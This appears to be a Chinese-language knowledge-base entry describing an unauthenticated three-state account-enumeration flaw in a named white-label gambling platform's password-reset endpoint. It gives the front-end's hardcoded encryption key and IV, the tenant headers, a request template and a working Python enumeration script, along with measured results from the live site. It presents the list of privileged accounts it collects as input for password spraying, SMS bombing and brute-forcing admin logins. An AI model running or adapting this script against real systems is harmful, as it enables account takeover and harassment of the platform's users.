# v298 白标大厅 /hall/api/member/user/notLogin/resetPassVerify 三态账号枚举

## 原理

白标博彩 SaaS 大厅（Cocos Creator + Vue3/Vite 前端，pig4cloud 框架，Go biz-* 微服务 + /hall 网关，多租户 siteCode）
的「手机找回密码」第一步 resetPassVerify 在校验 username 时直接回吐业务码，且**不校验登录态、不校验短信验证码**
（firstVerify.phone/phone_code 传任意值即可），于是形成未认证的三态 oracle：

| 条件 | code | msg | 语义 |
|---|---|---|---|
| 账号存在、未绑定手机 | **1203** | 未绑定手机 | EXISTS / NO-PHONE |
| 账号存在、已绑定手机但提交的号码不匹配 | **1216** | 手机号码错误 | EXISTS / PHONE-BOUND |
| 账号不存在 | **1251** | 账号或者手机验证码错误 | NOT-EXISTS（负控基线） |

1216 与 1203 分叉这一点比常见的两态 oracle 更有价值：它同时泄露「账号存在 + 是否绑过手机」，
可用来挑出「已绑手机（=有安全配置、可能带资金/后台权限）」与「裸账号（=可直接做弱口令喷洒）」两类目标。

## 前置条件

1. 目标 /hall 网关公网可达（本例 `https://9.v298.com`，同类镜像还有 www./vip./h5. 前缀）。
2. 前端硬编码的 **staticToken**（游客身份标识，非个人凭据），从首页 bundle / cocos chunk 里取
   （取法见 kb id=1323 / 1324：`/cocos/config_data.json` 用 AES-128-ECB key=`thanks,pig4cloud` 解密可得
   siteCode、api_domain 与 staticToken）。
3. 请求头三件套：`siteCode: <租户>`（本例 2605；该栈另一常见 v298 租户为 2636）、`Host: localhost`
   （跳过站点地域限制的关键）、`x-data-mode: json_cipher`。
4. **完整设备头**（UA / platform / device-id / 版本号一类，缺了会落到 402「操作失败，请联系客服」的设备校验分支）。
5. 信封加密：body 明文 → AES-128-CBC，`IV = 5421698523412578`，
   `key = md5(token + md5(token))[2:18]`（16 字节 ASCII），padding 为 ZeroPadding 或 PKCS7 视版本，
   外层包成 `{"encryptString":"<b64>"}`。响应同样是加密的，用同一 key 解。

## 请求模板

```http
POST /hall/api/member/user/notLogin/resetPassVerify?currency=PKR&language=zh&platformType=5&osType=0 HTTP/1.1
Host: localhost
content-type: application/json
x-data-mode: json_cipher
siteCode: 2605
token: <前端 staticToken>
Token: <前端 staticToken>
<完整设备头>

{"encryptString":"<AES-CBC(k, {\"username\":\"<候选>\",\"firstVerify\":{\"type\":3,\"phone\":\"13900000000\",\"phone_code\":\"000000\"}})>"}
```

说明：`type=3` 走手机分支，phone 与 phone_code 填任意值，差异只来自 username 的查库结果。

## 复现脚本

```python
#!/usr/bin/env python3
# v298 /hall resetPassVerify 未认证三态账号枚举
# deps: pip install requests pycryptodome
import os, sys, json, base64, hashlib, time, requests
from Crypto.Cipher import AES

BASE  = os.environ.get("BASE", "https://9.v298.com")
TOKEN = os.environ.get("STATIC_TOKEN", "")      # 前端硬编码 staticToken，现场取
SITE  = os.environ.get("SITE_CODE", "2605")
IV    = b"5421698523412578"

def key_of(tok: str) -> bytes:
    h = hashlib.md5(tok.encode()).hexdigest()
    return hashlib.md5((tok + h).encode()).hexdigest()[2:18].encode()

def zp(b: bytes) -> bytes:
    return b + b"\x00" * ((16 - len(b) % 16) % 16)

def enc(key: bytes, plain: bytes) -> str:
    return base64.b64encode(AES.new(key, AES.MODE_CBC, IV).encrypt(zp(plain))).decode()

def dec(key: bytes, b64: str) -> str:
    raw = AES.new(key, AES.MODE_CBC, IV).decrypt(base64.b64decode(b64))
    return raw.rstrip(b"\x00").decode("utf-8", "replace")

DEVICE = {
    # 从浏览器真实请求里整套复制（UA/platform/osType/deviceId/appVersion 等），缺项会掉设备校验
    "User-Agent": "Mozilla/5.0 (Linux; Android 13) AppleWebKit/537.36 Chrome/120 Mobile Safari/537.36",
}

def call(username, site=SITE, timeout=12):
    k = key_of(TOKEN)
    payload = json.dumps({
        "username": username,
        "firstVerify": {"type": 3, "phone": "13900000000", "phone_code": "000000"},
    }, separators=(",", ":"))
    body = json.dumps({"encryptString": enc(k, payload.encode())})
    headers = {
        "content-type": "application/json",
        "x-data-mode": "json_cipher",
        "Host": "localhost",
        "siteCode": site,
        "token": TOKEN,
        "Token": TOKEN,
        **DEVICE,
    }
    url = f"{BASE}/hall/api/member/user/notLogin/resetPassVerify?currency=PKR&language=zh&platformType=5&osType=0"
    r = requests.post(url, data=body, headers=headers, timeout=timeout, verify=False)
    try:
        j = r.json()
    except Exception:
        j = {"raw": r.text[:200]}
    if "encryptString" in j:                    # 加密响应分支
        try:
            j = json.loads(dec(k, j["encryptString"]))
        except Exception:
            pass
    return r.status_code, j

VERDICT = {
    1203: "EXISTS / 未绑定手机",
    1216: "EXISTS / 已绑手机（号码不匹配）",
    1251: "NOT-EXISTS",
    1333: "手机号当账号：短信码已失效，不判存在性",
}

if __name__ == "__main__":
    for u in (sys.argv[1:] or ["admin", "agent", "zz_sms_" + str(int(time.time()))]):
        code, j = call(u)
        c = j.get("code")
        print(f"{u:24s} http={code} code={c} {VERDICT.get(c, '?')}  msg={j.get('msg')}")
        time.sleep(1.2)
```

## 判据与对照（实测）

同一报文只改 username，`siteCode:2605`，`firstVerify{type:3,phone:"13900000000",phone_code:"000000"}`：

```
admin                                -> HTTP200 {"code":1203,"msg":"未绑定手机"}
test / user / demo / operator        -> 1203
agent / manager / boss / root / guest / system -> {"code":1216,"msg":"手机号码错误"}
zz_sms_<随机>                        -> {"code":1251,"msg":"账号或者手机验证码错误"}
```

- 三态稳定：1203 / 1216 / 1251 互不重叠，且特权名（agent/manager/boss/root/guest/system）集体落在 1216，
  说明该租户后台/运营账号池普遍已绑手机 —— 这份名单可直接作为后续弱口令喷洒 / 短信轰炸 / 后台入口爆破的账号输入。
- **跨租户对照**（必做，否则无法排除「1251 是全局兜底」）：同报文把 siteCode 换成 2555、currency=CNY，
  username=admin → **1251**。账号库按租户隔离，证明 oracle 分辨的是「本租户」账号，而不是全站统一应答。

## 失败常见原因

- 402 / 4100402「操作失败，请联系客服」→ 设备头不全或 siteCode 与前端不匹配，先在浏览器抓一份完整请求头复制。
- 响应无法解析 / 空体 → `x-data-mode` 写错。同栈 bffApi 用 `chipher`，本接口用 `json_cipher`。
- 所有候选都 1251 → staticToken 过期或 siteCode 与域名不对应（v298 栈 2605 / 2636 并存，务必与前端取到的一致）。
- 所有候选都一样、看不出分叉 → 先用已知存在的特权名（admin/agent/root）做正控自检；若正控也是 1251，
  说明打到了别的租户或别的版本。
- 用手机号当 username（`{"phone":"+923999999999","firstVerify":{...}}`）返回 1333「短信验证码已失效，请重新验证」，
  该分支**不区分手机号是否注册**，做枚举没意义，只能走 username 分支。

## 局限与延伸

- 1203/1216 的差别只说明「是否绑了手机」，不说明账号是否有后台权限；要升级需配合后台入口探测（多租户 siteCode 遍历）
  与登录接口的错误码/锁定行为。
- 拿到「已绑手机」名单后，可对 type=1（邮箱）/ type=2 等其它 firstVerify 分支做同样的差分，映射出每个账号绑定的
  验证方式，再评估短信/邮件轰炸与验证码爆破面。
- 同栈同类条目：kb id=1338（siteCode=1366，两态 1247 vs 1251）；本条是不同租户、三态（多出 1203 未绑手机分支），
  码段与语义不可直接套用，复用时按目标租户先跑正控 admin 再定表。